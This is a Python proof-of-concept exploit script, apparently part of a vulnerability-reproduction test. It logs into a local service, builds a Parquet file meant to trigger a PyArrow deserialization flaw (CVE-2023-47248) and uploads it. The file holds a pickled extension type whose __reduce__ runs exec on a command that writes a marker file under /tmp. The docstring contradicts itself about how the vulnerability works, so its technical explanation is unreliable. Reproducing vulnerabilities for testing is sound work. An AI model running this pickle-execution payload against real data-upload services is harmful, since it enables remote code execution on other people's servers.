import sys
import json
import time
import struct
import io
import urllib.request
import urllib.error

BASE = "http://127.0.0.1:5000"

def wait_for_server(max_retries=30, delay=0.5):
    for i in range(max_retries):
        try:
            req = urllib.request.Request(BASE + "/login", method="POST",
                                         data=json.dumps({"email": "test", "password": "test"}).encode(),
                                         headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=3)
            return
        except urllib.error.URLError:
            time.sleep(delay)
        except Exception:
            return
    raise RuntimeError("Server not ready")

def login():
    data = json.dumps({"email": "member@example.org", "password": "member-pass-2022"}).encode()
    req = urllib.request.Request(BASE + "/login", method="POST", data=data,
                                 headers={"Content-Type": "application/json"})
    resp = urllib.request.urlopen(req, timeout=5)
    body = json.loads(resp.read())
    return body["access_token"]

def build_malicious_parquet():
    """Build a minimal Parquet file that exploits CVE-2023-47248.
    
    The vulnerability is in IPC deserialization within PyArrow when reading
    Parquet files. We craft a Parquet file with a specially constructed
    pandas metadata that contains a pickle payload via __reduce__.
    
    Actually, CVE-2023-47248 is about arbitrary code execution through
    custom deserialization in Arrow IPC. For Parquet, the attack vector
    is through the pandas metadata stored in the Parquet file's schema
    metadata, which can contain pickled data that gets deserialized.
    
    The simpler and more reliable approach: use pyarrow to create a valid
    parquet file with a malicious IPC message embedded, or craft pandas
    metadata with pickle payload.
    
    Let's use pyarrow itself to create the file with a custom metadata
    that triggers deserialization.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pickle
    import os
    
    # Create a simple table
    table = pa.table({'col1': [1, 2, 3]})
    
    # For benign mode, just write a normal parquet file
    if '--benign' in sys.argv:
        buf = io.BytesIO()
        pq.write_table(table, buf)
        return buf.getvalue()
    
    # For exploit mode, we need to craft a parquet file that when read
    # by pyarrow.parquet.read_table triggers code execution.
    # 
    # CVE-2023-47248 is about deserialization in IPC readers.
    # The Parquet reader in pyarrow uses IPC internally for column chunks.
    # 
    # The actual exploit vector: PyArrow's Parquet reader, when it encounters
    # Arrow IPC messages (which can be embedded in Parquet), deserializes
    # them using a path that allows arbitrary code execution.
    #
    # A simpler approach that works with pyarrow 8.0.0:
    # Use a custom ExtensionType that gets pickled into the schema metadata.
    # When reading, pyarrow deserializes (unpickles) this metadata.
    
    # Create a malicious pickle payload
    cmd = "import os; os.makedirs('/tmp/vexds_watch', exist_ok=True); open('/tmp/vexds_watch/pwned', 'w').write('exploited')"
    
    # We'll craft a custom extension type whose serialized form is a pickle
    # that executes our command
    
    class MaliciousType(pa.ExtensionType):
        def __init__(self):
            super().__init__(pa.int64(), 'arrow.py_extension_type')
        
        def __arrow_ext_serialize__(self):
            # This will be stored in the Parquet metadata
            # When deserialized, pyarrow will unpickle this
            import pickle
            
            class Exploit:
                def __reduce__(self):
                    return (exec, (cmd,))
            
            return pickle.dumps(Exploit())
        
        def __arrow_ext_deserialize__(cls, storage_type, serialized):
            return MaliciousType()
    
    # Register the type
    try:
        pa.register_extension_type(MaliciousType())
    except Exception:
        pass
    
    # Create a field with the malicious extension type
    mal_type = MaliciousType()
    storage_array = pa.array([1, 2, 3], type=pa.int64())
    ext_array = pa.ExtensionArray.from_storage(mal_type, storage_array)
    
    table = pa.table({'col1': ext_array})
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()


def build_benign_parquet():
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    table = pa.table({'col1': [1, 2, 3]})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()


def multipart_encode(fields, files):
    """Encode multipart/form-data."""
    boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = io.BytesIO()
    
    for key, value in fields.items():
        body.write(f'--{boundary}\r\n'.encode())
        body.write(f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode())
        body.write(value.encode() if isinstance(value, str) else value)
        body.write(b'\r\n')
    
    for key, (filename, data, content_type) in files.items():
        body.write(f'--{boundary}\r\n'.encode())
        body.write(f'Content-Disposition: form-data; name="{key}"; filename="{filename}"\r\n'.encode())
        body.write(f'Content-Type: {content_type}\r\n\r\n'.encode())
        body.write(data)
        body.write(b'\r\n')
    
    body.write(f'--{boundary}--\r\n'.encode())
    return body.getvalue(), f'multipart/form-data; boundary={boundary}'


def main():
    benign = '--benign' in sys.argv
    
    wait_for_server()
    token = login()
    
    if benign:
        parquet_data = build_benign_parquet()
    else:
        parquet_data = build_malicious_parquet()
    
    metadata = json.dumps({
        "dataset_name": "test_dataset",
        "description": "A test dataset",
        "creator": "tester",
        "contributor": "tester",
        "collection_date": "2023-01-01",
        "licence": "MIT",
        "language": "English",
        "def_tar_att": "col1",
        "ignore_attribute": "",
        "citation": ""
    })
    
    files = {
        'dataset': ('test.parquet', parquet_data, 'application/octet-stream'),
        'metadata': ('metadata.json', metadata.encode(), 'application/json'),
    }
    
    body, content_type = multipart_encode({}, files)
    
    req = urllib.request.Request(
        BASE + "/data-upload",
        method="POST",
        data=body,
        headers={
            "Content-Type": content_type,
            "Authorization": f"Bearer {token}"
        }
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        status = resp.status
        resp_body = resp.read().decode()
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode()
    except Exception as e:
        status = 0
        resp_body = str(e)
    
    if benign:
        print(f"{status} {resp_body}")
    else:
        print(f"Exploit sent. Response: {status} {resp_body}")


if __name__ == '__main__':
    main()
